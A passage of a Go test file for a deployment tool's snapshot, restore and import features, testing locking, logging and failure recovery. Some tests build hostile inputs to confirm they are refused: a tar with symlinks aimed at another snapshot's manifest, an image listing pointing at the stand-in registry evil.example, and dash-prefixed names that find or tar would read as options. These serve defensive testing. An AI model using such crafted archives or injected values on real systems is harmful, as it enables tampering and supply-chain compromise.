	if len(rs) > 0 || !strings.Contains(out, "no release snapshot: the environment is marked") {
		t.Errorf("a release snapshot %+v of the data a killed sync holder left, taken before the settle marked it:\n%s", rs, out)
	}
}

// A release with release snapshots on whose session dies right after its
// fetch: the stopped pass left the services down, waitBeat saw the session
// alive, and the write that then probes for it ("the images of <id> are
// ready", PIPE ignored) fails, which set -e ends the script on. Every exit
// before the switch must start what the stopped pass left stopped, as
// not_live's hook does; here the server's devopsy fails that one write.
func TestReleaseSnapshotReadyWriteFails(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.snapshotted("prod", "true", false)
	s.releaseProd(nil)
	// The server's devopsy: the real one, but for that write.
	bin := filepath.Join(filepath.Dir(s.root), "bin", "devopsy")
	if err := os.Remove(bin); err != nil {
		t.Fatal(err)
	}
	write(t, bin, "#!/bin/sh\ncase \"$*\" in \"--say info the images of \"*\" are ready\") exit 1 ;; esac\nexec '"+binary+"' \"$@\"\n", 0o755)
	before := s.current("prod")
	s.logs()
	out, code := s.run(nil, "@prod", "--release")
	docker, _ := s.logs()
	if code == 0 || s.current("prod") != before {
		t.Fatalf("the release went live (%d), current %s (was %s):\n%s", code, s.current("prod"), before, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); len(down) > 0 || strings.Contains(readString(filepath.Join(base, ".devopsy-sync.services")), "snapshot ") {
		t.Errorf("the release ended before its switch with %v left stopped (record: %q):\n%s\n%s", down, readString(filepath.Join(base, ".devopsy-sync.services")), out, docker)
	}
}

// A marked environment is refused a restore whose snapshot lacks a volume there:
// that volume would stay as the cut copy left it, under a restore that says
// it completed. Before anything stops.
func TestRestoreMarkedSnapshotLacksVolume(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	s.labels("FAKE_DB_VOLUME=dbdata")
	if err := os.MkdirAll(filepath.Join(s.log+".vol", "shop-prod_dbdata"), 0o755); err != nil {
		t.Fatal(err)
	}
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, remote.SyncIncompleteFile), remote.IncompleteLine("2026-10-22 10:00:00", "vm1:live", remote.IncompleteCopy, "the copy was cut", ""), 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "has no volume dbdata, which would stay as the cut copy left it: nothing restored") {
		t.Errorf("a restore into a marked environment, its snapshot lacking a volume (%d):\n%s", code, out)
	}
	if strings.Contains(docker, " stop ") || strings.Contains(docker, "-extract-") {
		t.Errorf("it stopped or wrote before refusing:\n%s", docker)
	}
}

// A restore with release snapshots on whose data step cannot write its
// mark (a disk full right there; here the mark's path is a directory)
// after it turned the release snapshot's lines into its own stop lines:
// nothing restored, so what that snapshot stopped must start again, as
// when the step refuses before that. Left as stop lines without a mark,
// nothing starts them: not the script's hook, which looks for snapshot
// lines, nor the next settle, which starts only those.
func TestRestoreMarkFailsStartsReleaseSnapshotSet(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{}, {"--no-code"}} {
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: {enabled: true, keep: all}}}")
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		m := snapshotID.FindStringSubmatch(out)
		if code != 0 || m == nil {
			t.Fatalf("%v: take (%d):\n%s", args, code, out)
		}
		base := filepath.Join(s.root, "shop", "prod")
		if err := os.Mkdir(filepath.Join(base, remote.SyncIncompleteFile), 0o755); err != nil {
			t.Fatal(err)
		}
		s.logs()
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		docker, _ := s.logs()
		if code == 0 || !strings.Contains(out, "nothing restored") || strings.Contains(docker, "-extract-") {
			t.Fatalf("%v: a restore whose mark cannot be written (%d):\n%s\n%s", args, code, out, docker)
		}
		if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); len(down) > 0 {
			t.Errorf("%v: nothing restored, and %v left stopped (record: %q):\n%s", args, down, readString(filepath.Join(base, ".devopsy-sync.services")), out)
		}
	}
}

// An entry of mnt whose name starts with a dash (./mnt/-files) is
// refused where labels are read, as one with whitespace is: the tools
// that carry entries take them as arguments, and the take's find read
// the bare name as a predicate (on a server, pipefail failed every take;
// in the fake, whose pipe hid find's failure, the tar came out empty).
// Refused before anything stops.
func TestSnapshotEntryLeadingDash(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT=/-files\n", 0o644)
	write(t, filepath.Join(s.mnt("prod"), "-files", "a.jpg"), "pic\n", 0o644)
	s.logs()
	out, code := s.run(nil, "@prod", "--snapshot")
	if code == 0 || !strings.Contains(out, "./mnt/-files: an entry of mnt a copy carries cannot have whitespace in its name, start with a dash or be ! or (: rename it") {
		t.Errorf("a take of mnt/-files (%d):\n%s", code, out)
	}
	if docker, _ := s.logs(); strings.Contains(docker, " stop ") {
		t.Errorf("a refused take stopped something:\n%s", docker)
	}
	// A named volume whose key starts with a dash (compose takes -data
	// as a key, its name shop-prod_-data) reaches the same tools as a
	// bare argument: the take's find "$2" (a volume's tar, -C /m/volumes)
	// and --export's tar -C /vol <key>. Refused as an entry is, where
	// labels are read: a release's mounts check, before its switch.
	s = newSyncSetup(t)
	s.labels("FAKE_DB_VOLUME=-data")
	out, code = s.run(nil, "@prod", "--release")
	if code == 0 || !strings.Contains(out, "the volume -data: a named volume a copy carries cannot have whitespace in its key or start with a dash: rename it") {
		t.Errorf("a release with the volume -data (%d):\n%s", code, out)
	}
}

// A service with data that mounts no entry of mnt and no named volume
// (copy=custom or none, which the mounts check names as the way for one:
// a database whose image declares an anonymous volume, say) has data no
// snapshot holds: the take refuses, as for one writing a bind from
// outside the project, rather than taking a snapshot that restores as
// complete with that data left as it is.
func TestSnapshotDataServiceWithoutFiles(t *testing.T) {
	t.Parallel()
	for _, db := range []string{"stream+own", "keep+own"} {
		s := newSyncSetup(t)
		write(t, s.log+".shop-prod", "FAKE_DB="+db+"\nFAKE_DB_NO_BIND=1\n", 0o644)
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		if code == 0 {
			t.Errorf("FAKE_DB=%s: db has data and nothing a snapshot holds, and the take went through:\n%s", db, out)
		}
	}
}

// A release snapshot whose tars are being made from the mirror, detached
// after its release went live, is one being taken: --snapshots says IN
// PROGRESS, never INCOMPLETE, which its help says is one cut off, and
// --status says a snapshot is taken. The detached tar holds the snapshot
// lock (the real flock: Linux). A --no-code restore with release
// snapshots on takes one the same way, its tars detached too.
func TestReleaseSnapshotTarListedInProgress(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	for _, c := range []struct {
		name string
		args []string
	}{
		{"a release", []string{"--release"}},
		{"a --no-code restore", []string{"--snapshots", "restore", "", "--no-code", "--yes"}},
	} {
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: true, mirror: true}}")
		s.releaseProd(nil)
		args := append([]string{"@prod"}, c.args...)
		if i := slices.Index(args, ""); i >= 0 {
			out, code := s.run(nil, "@prod", "--snapshot")
			m := snapshotID.FindStringSubmatch(out)
			if code != 0 || m == nil {
				t.Fatalf("%s: take (%d):\n%s", c.name, code, out)
			}
			args[i] = m[1]
		}
		started := filepath.Join(t.TempDir(), "started")
		if out, code := s.run([]string{"FAKE_SLOW_TAR=" + started, "FAKE_REAL_FLOCK=" + flock}, args...); code != 0 {
			t.Fatalf("%s (%d):\n%s", c.name, code, out)
		}
		for start := time.Now(); !fileExists(started) && time.Since(start) < startWait; time.Sleep(50 * time.Millisecond) {
		}
		if !fileExists(started) {
			t.Fatalf("%s: the release snapshot's detached tar never started", c.name)
		}
		out, code := s.run(nil, "@prod", "--snapshots")
		status, scode := s.run([]string{"FAKE_REAL_FLOCK=" + flock}, "@prod", "--status")
		write(t, started+".go", "", 0o644)
		s.waitReleaseTars()
		if code != 0 || strings.Contains(out, "INCOMPLETE") || !strings.Contains(out, "IN PROGRESS") {
			t.Errorf("%s: --snapshots while its release snapshot's tars are made (%d):\n%s", c.name, code, out)
		}
		if scode != 0 || !strings.Contains(status, "snapshot") {
			t.Errorf("%s: --status while its release snapshot's tars are made (%d):\n%s", c.name, scode, status)
		}
	}
}

// A release snapshot's detached tar outlives its session and says its lines (its tars, the
// snapshot taken, its pruning) in its release's snapshot log, proven by that session's token,
// never in the server log a later session follows. A later session that runs without the snapshot
// lock, a reload here, shows none of them, so none as a line of devopsy's unproven, which reads as
// a step's forgery: color forced, a line the session proved is painted as devopsy's own, and any
// other row stays as it came. --log then shows the tar's part whole, after the reload's, never
// inside it. Under the real flock (Linux), so that only sessions a server's snapshot lock lets
// overlap the tar do.
func TestLaterSessionShowsNoUnprovenLineOfADetachedTar(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	s := newSyncSetup(t)
	conf := filepath.Join(s.dot, "config.yaml")
	write(t, conf, strings.Replace(readString(conf), "  release: deploy\n", "  release: deploy\n  reload: deploy\n", 1), 0o644)
	s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: true, mirror: true}}")
	s.env = append(s.env, "FAKE_REAL_FLOCK="+flock)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("the second release (%d):\n%s", code, out)
	}
	s.waitReleaseTars()
	snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
	first := releaseSnapshots(snaps)
	if len(first) != 1 {
		t.Fatalf("release snapshots after the second release: %+v, want one", first)
	}
	// The third release's detached tar, held in its tars, then the reload, held in its step, its
	// tail following the release's server log: both let go as soon as the test has what it held
	// them for, whatever ends it.
	started, held := filepath.Join(t.TempDir(), "started"), filepath.Join(t.TempDir(), "held")
	t.Cleanup(func() {
		write(t, started+".go", "", 0o644)
		write(t, held+".go", "", 0o644)
	})
	if out, code := s.run([]string{"FAKE_SLOW_TAR=" + started}, "@prod", "--release"); code != 0 {
		t.Fatalf("the third release (%d):\n%s", code, out)
	}
	waitFile(t, started, "the third release's detached tar", startWait, func() string { return readString(s.log) })
	cmd, out := s.start([]string{"FAKE_DEPLOY_WAIT=" + held, "FORCE_COLOR=1"}, nil, "@prod", "--reload")
	waitFile(t, held, "the reload's step", startWait, func() string { return readString(s.log) })
	// The tar goes on while the reload follows the log: its tars, then, the release's session
	// gone, its pruning of the second release's snapshot, the last thing it says.
	write(t, started+".go", "", 0o644)
	pruned := false
	for start := time.Now(); !pruned && time.Since(start) < startWait; time.Sleep(50 * time.Millisecond) {
		pruned = !fileExists(filepath.Join(snaps.snaps, first[0].id))
	}
	write(t, held+".go", "", 0o644)
	if err := cmd.Wait(); err != nil || !pruned {
		t.Fatalf("the reload (%v), the second release's snapshot %s pruned by the third's detached tar meanwhile: %v:\n%s", err, first[0].id, pruned, out)
	}
	for _, line := range strings.Split(out.String(), "\n") {
		if strings.HasPrefix(line, report.Prefix) {
			t.Errorf("the reload shows a line of devopsy's its session did not prove, a detached tar's: %q", line)
		}
	}
	// --log shows the tar's part whole, after the reload's (whose part began in the server's log
	// before the tar's last lines), under its own heading, never inside the reload's part.
	log, code := s.run(nil, "@prod", "--log")
	reload, ended := strings.Index(log, "(reload)"), strings.Index(log, "reload exited 0")
	before, tar, ok := strings.Cut(log, remote.SnapshotLogAnchor)
	if code != 0 || !ok || reload < 0 || ended < reload || ended > len(before) || strings.Contains(log[reload:ended], "snapshot") ||
		!strings.Contains(tar, " taken\n") || !strings.Contains(tar, "removing snapshot "+first[0].id) || strings.Contains(tar, remote.LogAnchor) {
		t.Errorf("--log (%d), the tar's part not whole after the reload's:\n%s", code, log)
	}
}

// A manual snapshot's tars, past its stopped pass, hold the snapshot lock alone and write the
// snapshot log, which only that lock guards, its session following it; a reload meanwhile holds
// the release lock and follows the server's log. Neither session relays the other's frames, which
// its reader, holding only its own token, would show as lines of devopsy's unproven, and --log
// shows the take's part right after its anchor, under the snapshot log's heading. Color forced, a
// line the session proved is painted as devopsy's own, and any other row stays as it came. Under
// the real flock (Linux), so that only sessions a server's locks let overlap the take's tars do.
func TestManualTakeAndReloadShowNoUnprovenLineOfTheOther(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	s := newSyncSetup(t)
	conf := filepath.Join(s.dot, "config.yaml")
	write(t, conf, strings.Replace(readString(conf), "  release: deploy\n", "  release: deploy\n  reload: deploy\n", 1), 0o644)
	s.mirrored("prod")
	s.env = append(s.env, "FAKE_REAL_FLOCK="+flock)
	s.releaseProd(nil)
	started, held := filepath.Join(t.TempDir(), "started"), filepath.Join(t.TempDir(), "held")
	t.Cleanup(func() {
		write(t, started+".go", "", 0o644)
		write(t, held+".go", "", 0o644)
	})
	// The take, held in its tars past its stopped pass, then the reload, held in its step, both
	// following the current release's server log.
	take, takeOut := s.start([]string{"FAKE_SLOW_TAR=" + started, "FORCE_COLOR=1"}, nil, "@prod", "--snapshot")
	waitFile(t, started, "the take's tars", startWait, func() string { return takeOut.String() + readString(s.log) })
	reload, reloadOut := s.start([]string{"FAKE_DEPLOY_WAIT=" + held, "FORCE_COLOR=1"}, nil, "@prod", "--reload")
	waitFile(t, held, "the reload's step", startWait, func() string { return reloadOut.String() + readString(s.log) })
	write(t, started+".go", "", 0o644)
	takeErr := take.Wait()
	write(t, held+".go", "", 0o644)
	reloadErr := reload.Wait()
	if takeErr != nil || reloadErr != nil {
		t.Fatalf("the take (%v):\n%s\nthe reload (%v):\n%s", takeErr, takeOut, reloadErr, reloadOut)
	}
	for who, out := range map[string]string{"the take": takeOut.String(), "the reload": reloadOut.String()} {
		for _, line := range strings.Split(out, "\n") {
			if strings.HasPrefix(line, report.Prefix) {
				t.Errorf("%s shows a line of devopsy's its session did not prove, the other's: %q", who, line)
			}
		}
	}
	m := snapshotID.FindStringSubmatch(takeOut.String())
	log, code := s.run(nil, "@prod", "--log")
	if m == nil {
		t.Fatalf("the take named no snapshot:\n%s", takeOut)
	}
	_, part, _ := strings.Cut(log, m[0])
	part, _, ended := strings.Cut(part, "snapshot exited 0")
	if code != 0 || !ended || !strings.Contains(part, remote.SnapshotLogAnchor+"\n") || !strings.Contains(part, "snapshot "+m[1]+" taken") {
		t.Errorf("--log (%d), the take's part not after its anchor under the snapshot log's heading:\n%s", code, log)
	}
}

// A release snapshot's detached tar and a manual take write the same snapshot log, each under the
// snapshot lock: a take started while the tar still runs waits for it, then follows the log from
// where its own part starts. Its session shows none of the tar's frames, which its reader,
// holding only its own token, would show as lines of devopsy's unproven, and --log shows the
// take's part at its anchor and the release snapshot's last, each once under the snapshot log's
// heading. Color forced, a line the session proved is painted as devopsy's own, and any other row
// stays as it came. Under the real flock (Linux), so that the take waits as on a server.
func TestTakeBehindADetachedTarShowsNoLineOfIt(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	s := newSyncSetup(t)
	s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: true, mirror: true}}")
	s.env = append(s.env, "FAKE_REAL_FLOCK="+flock)
	s.releaseProd(nil)
	started := filepath.Join(t.TempDir(), "started")
	t.Cleanup(func() { write(t, started+".go", "", 0o644) })
	// The second release takes a release snapshot, its detached tar held, then the take, which
	// waits for the snapshot lock the tar holds.
	if out, code := s.run([]string{"FAKE_SLOW_TAR=" + started}, "@prod", "--release"); code != 0 {
		t.Fatalf("the second release (%d):\n%s", code, out)
	}
	waitFile(t, started, "the release snapshot's detached tar", startWait, func() string { return readString(s.log) })
	take, takeOut := s.start([]string{"FORCE_COLOR=1"}, nil, "@prod", "--snapshot")
	for start := time.Now(); !strings.Contains(takeOut.String(), "waiting for another snapshot"); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("the take never waited for the snapshot lock the tar holds:\n%s", takeOut)
		}
	}
	write(t, started+".go", "", 0o644)
	if err := take.Wait(); err != nil {
		t.Fatalf("the take (%v):\n%s", err, takeOut)
	}
	for _, line := range strings.Split(takeOut.String(), "\n") {
		if strings.HasPrefix(line, report.Prefix) {
			t.Errorf("the take shows a line of devopsy's its session did not prove, the tar's: %q", line)
		}
	}
	s.waitReleaseTars()
	m := snapshotID.FindStringSubmatch(takeOut.String())
	if m == nil {
		t.Fatalf("the take named no snapshot:\n%s", takeOut)
	}
	log, code := s.run(nil, "@prod", "--log")
	_, part, _ := strings.Cut(log, m[0])
	part, last, ended := strings.Cut(part, "snapshot exited 0")
	if code != 0 || !ended || strings.Count(log, remote.SnapshotLogAnchor) != 2 || !strings.Contains(part, remote.SnapshotLogAnchor+"\n") || !strings.Contains(part, "snapshot "+m[1]+" taken") ||
		!strings.Contains(last, remote.SnapshotLogAnchor+"\n") || !strings.Contains(last, " taken\n") {
		t.Errorf("--log (%d), the take's part not at its anchor or the release snapshot's not last, each once:\n%s", code, log)
	}
}

// A restore's check reads each tar through a FIFO its util container
// writes (unzstd). A devopsy killed outright (SIGKILL, its group killed)
// after docker run started but before the container opened the FIFO
// leaves that container blocked on the open for good: no reader comes,
// --rm never fires, and it keeps the check's name, which is the same for
// every check of that snapshot (no pid in it). Every later check of the
// snapshot must still run, as an import's extracting containers do
// (dockerRunFresh: one of that very name removed first), else the
// snapshot cannot be restored or imported until someone runs docker rm
// -f by hand. FAKE_SAME_NAME lists a container of the exact name asked
// for, FAKE_STALE_CHECK refuses the name until it is removed.
func TestSnapshotCheckStaleContainer(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
	out, code = s.run([]string{"FAKE_STALE_CHECK=1", "FAKE_SAME_NAME=1"}, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if code != 0 || readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("a restore with a stale check container of its name left (%d):\n%s", code, out)
	}
}

// A take is one consistent moment of the data it holds: a service with no
// data label that mounts one of its entries writable (a worker writing
// app's files, db here, with app's mnt/db) and depends on no service
// with data writes on through the copy unless it stops too, as a
// restore stops any service mounting what it writes, a label or not.
func TestSnapshotStopsUnlabeledWriter(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_DB=none\nFAKE_APP_MOUNT=/db\n", 0o644)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if got := tarNames(t, filepath.Join(s.root, "shop", "prod", "snapshots", m[1], "data", "mnt.db.tar.zst")); !slices.Contains(got, "db/ibdata") {
		t.Fatalf("the take's tar of mnt/db: %v", got)
	}
	stops := regexp.MustCompile(`(?m) stop ([a-z ]+)$`).FindAllStringSubmatch(docker, -1)
	if len(stops) == 0 || !slices.Contains(strings.Fields(stops[0][1]), "db") {
		t.Errorf("db writes mnt/db, which the take copies, and ran on through it (stops %v):\n%s", stops, out)
	}
}

// An imported snapshot's files are anyone's: one whose manifest is a
// symbolic link to another snapshot's (its id known to whoever read an
// export from this server: the tar names it) must not make the import
// write that snapshot's manifest, which it rewrites (kind, imported) in
// place of its own, nor read the other's data as its own.
func TestSnapshotImportManifestLink(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	before := readString(filepath.Join(snaps, m[1], remote.SnapshotManifest))
	// The crafted import: a directory of its own whose manifest and data
	// are links to the taken snapshot's, as they sit beside the import's
	// directory ($snaps/.import.<pid>/<id>).
	var crafted bytes.Buffer
	tw := tar.NewWriter(&crafted)
	id := "20300101000000"
	_ = tw.WriteHeader(&tar.Header{Name: id + "/", Typeflag: tar.TypeDir, Mode: 0o700})
	_ = tw.WriteHeader(&tar.Header{Name: id + "/" + remote.SnapshotManifest, Typeflag: tar.TypeSymlink, Linkname: "../../" + m[1] + "/" + remote.SnapshotManifest, Mode: 0o777})
	_ = tw.WriteHeader(&tar.Header{Name: id + "/" + remote.SnapshotData, Typeflag: tar.TypeSymlink, Linkname: "../../" + m[1] + "/" + remote.SnapshotData, Mode: 0o777})
	_ = tw.Close()
	_, errs, code := s.runIO(nil, crafted.Bytes(), "@prod", "--snapshots", "import")
	if after := readString(filepath.Join(snaps, m[1], remote.SnapshotManifest)); after != before {
		t.Errorf("the import (%d) wrote snapshot %s's manifest through the imported one's link:\n%s\nwas:\n%s\nimport:\n%s", code, m[1], after, before, errs)
	}
	if code == 0 {
		t.Errorf("an import whose files are links to another snapshot's was stored:\n%s", errs)
	}
}

// An imported snapshot's images listing is anyone's, like its record: an
// import, and a --no-code restore, pull a data service's missing image
// only in the repository the current release lists for that service,
// never one the snapshot names (a registry of the tar's author, the
// pull then bookmarked as this environment's).
// pulledEvil is a pull or a bookmark of the crafted snapshot's repository
// in the fake docker's log.
var pulledEvil = regexp.MustCompile(`(?m)^\S* (pull|tag) .*evil\.example/`)

func TestSnapshotImportPullsOwnRepository(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	// The export, its listing and record naming another repository's
	// image for db, pulled, with a digest this server does not have.
	digest := "sha256:" + strings.Repeat("e", 64)
	var crafted bytes.Buffer
	tw := tar.NewWriter(&crafted)
	for tr := tar.NewReader(bytes.NewReader(exported)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		data, _ := io.ReadAll(tr)
		switch h.Name {
		case m[1] + "/" + images.ListFile:
			data = []byte("evil.example/x\tsha256:evilid\tdb\tpulled\t" + digest + "\n")
		case m[1] + "/" + remote.SnapshotData + "/images":
			data = []byte("image\tdb\tevil.example/x@" + digest + "\tsha256:evilid\tevil.example/x@" + digest + "\n")
		}
		h.Size = int64(len(data))
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	_ = tw.Close()
	s.logs()
	_, errs, code = s.runIO(nil, crafted.Bytes(), "@prod", "--snapshots", "import")
	docker, _ := s.logs()
	if pulledEvil.MatchString(docker) {
		t.Errorf("the import (%d) pulled or bookmarked an image of the repository the snapshot names:\n%s\n%s", code, docker, errs)
	}
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if im == nil {
		return
	}
	out, code = s.run(nil, "@prod", "--snapshots", "restore", im[1], "--no-code", "--yes")
	docker, _ = s.logs()
	if pulledEvil.MatchString(docker) {
		t.Errorf("the --no-code restore (%d) pulled or bookmarked an image of the repository the snapshot names:\n%s\n%s", code, docker, out)
	}
}

// A restore holds a pulled data service on the image its data ran when
// the snapshot was taken (Land, devopsy-compose.yaml), and its
// run step's up makes the container again on it. A run step that leaves
// that service stopped (one that ups only some services, what
// startLeftDown is for) leaves its container the one from before, on
// another image: a plain compose start runs that image on the restored
// data, against the hold and the history, where an import's restore
// makes it again first (restoreServices, images.Recreate).
func TestRestoredStartsOnHeldImage(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	// As the restore's data step leaves it: db held on the snapshot's
	// image, its container the one from before (another image), stopped
	// by the restore and still down after the run step.
	write(t, filepath.Join(base, s.current("prod"), "devopsy-compose.yaml"),
		"services:\n  \"db\":\n    image: \"y@sha256:snap\"\n    labels:\n      \"devopsy.digest\": \"y@sha256:snap\"\n", 0o644)
	write(t, s.log+".containers.shop-prod", "db y@sha256:old\n", 0o644)
	write(t, filepath.Join(base, ".devopsy-sync.services"), "stop db release.1\n", 0o644)
	write(t, s.log+".stopped.shop-prod", "db\n", 0o644)
	cmd := exec.Command(binary, remote.SnapshotStepFlag, "restored", filepath.Join(base, "snapshots", "20261026000000"))
	cmd.Dir = filepath.Join(base, "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-prod", "PWD="+cmd.Dir)
	out, err := cmd.CombinedOutput()
	docker, _ := s.logs()
	if err != nil || strings.Contains(docker, " start db") && !strings.Contains(docker, "up -d --no-deps --wait db") {
		t.Errorf("restored (%v): db started on its container's old image, never made again on the image its restored data is held on:\n%s\n%s", err, out, docker)
	}
}

// A restore brings the snapshot's data back with its history (its data
// step, Land): nothing is held, and the history's window is the
// snapshot's from an import line. A full restore checks nothing; a
// --no-code one checks the current release's labels against the
// snapshot's data first, refusing a lower version before anything stops
// unless --accept-image, which the operator's command carries to the
// server's check and data step.
func TestRestoreDataVersion(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{"--no-code"}, {}} {
		s := newSyncSetup(t)
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		m := snapshotID.FindStringSubmatch(out)
		if code != 0 || m == nil {
			t.Fatalf("%v: take (%d):\n%s", args, code, out)
		}
		base := filepath.Join(s.root, "shop", "prod")
		snap := filepath.Join(base, "snapshots", m[1])
		// The snapshot: db ran mariadb:11.8 at 11.8 when it was taken.
		write(t, filepath.Join(snap, images.ListFile), "mariadb:11.8\tsha256:snap\tdb\tpulled\tmariadb@sha256:snap\t\t\t11.8\t11.8\n", 0o644)
		write(t, filepath.Join(snap, remote.SnapshotData, "images"), "data\tdb\nran\t1\tdb\tran\tmariadb:11.8\tsha256:snap\tmariadb@sha256:snap\t11.8\t11.8\n", 0o600)
		// Since: the current release runs mariadb:11.4 at 11.4, accepted.
		current := filepath.Join(base, "current")
		write(t, releaseFile(t, current, images.ListFile), "shop-prod-app\t\tapp\town\nmariadb:11.4\tsha256:four\tdb\tpulled\tmariadb@sha256:four\t\t\t11.4\t11.4\n", 0o644)
		history := filepath.Join(base, images.HistoryFile)
		write(t, history, "1\tdb\tran\tmariadb:11.8\tsha256:snap\tmariadb@sha256:snap\t11.8\t11.8\n2\tdb\tforced\tmariadb:11.4\tsha256:four\tmariadb@sha256:four\t11.4\t11.4\n", 0o644)
		// Both images there, by their names too.
		env := []string{"FAKE_DB_IMAGE=mariadb:11.4", "FAKE_DB_VERSION=11.4", "FAKE_IMAGES=sha256:four=mariadb@sha256:four sha256:snap=mariadb@sha256:snap", "FAKE_NAMES=mariadb:11.4=sha256:four mariadb:11.8=sha256:snap"}
		restore := append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)
		if len(args) == 0 {
			// A full restore's labels are its snapshot's code's.
			env = []string{"FAKE_DB_IMAGE=mariadb:11.8", "FAKE_DB_VERSION=11.8", env[2], env[3]}
		}
		if len(args) > 0 {
			// Refused with --with-env, its fix runs it again with it.
			s.logs()
			if out, code := s.run(env, append(append([]string{}, restore...), "--with-env")...); code == 0 || !strings.Contains(out, "--snapshots restore "+m[1]+" --no-code --with-env --accept-image db") {
				t.Fatalf("%v: a --no-code restore --with-env below the snapshot's version (%d):\n%s", args, code, out)
			}
			s.logs()
			out, code = s.run(env, restore...)
			docker, _ := s.logs()
			if code == 0 || !strings.Contains(out, "db: devopsy.data.version=11.4 is lower than the snapshot's data's version, 11.8") || !strings.Contains(out, "--snapshots restore "+m[1]+" --no-code --accept-image db") || strings.Contains(docker, " stop ") {
				t.Fatalf("%v: a --no-code restore below the snapshot's version (%d):\n%s\n%s", args, code, out, docker)
			}
			restore = append(restore, "--accept-image", "db")
		}
		out, code = s.run(env, restore...)
		if code != 0 {
			t.Fatalf("%v: the restore (%d):\n%s", args, code, out)
		}
		if c := readString(releaseFile(t, current, images.ComposeFile)); heldIn(c, strings.TrimPrefix(env[0], "FAKE_DB_IMAGE=")) {
			t.Errorf("%v: something held after the restore:\n%s", args, c)
		}
		h := readString(history)
		want := "\tdb\t" + images.Imported + "\tmariadb:11.8\tsha256:snap\t"
		if len(args) > 0 {
			want = "\tdb\t" + images.Forced + "\tmariadb:11.4\t"
		}
		if !strings.Contains(h, want) || strings.Count(h, "\n") > 3 {
			t.Errorf("%v: the history after the restore:\n%s", args, h)
		}
	}
}

// A --no-code restore of data from before a hold (db held on 12.1 by a
// restart, the snapshot's data at 11.8, the release's own label 11.8)
// runs the release's own image again, its hold gone from its compose
// file: the held image would upgrade the restored data again (review).
func TestRestoreDataUnholds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
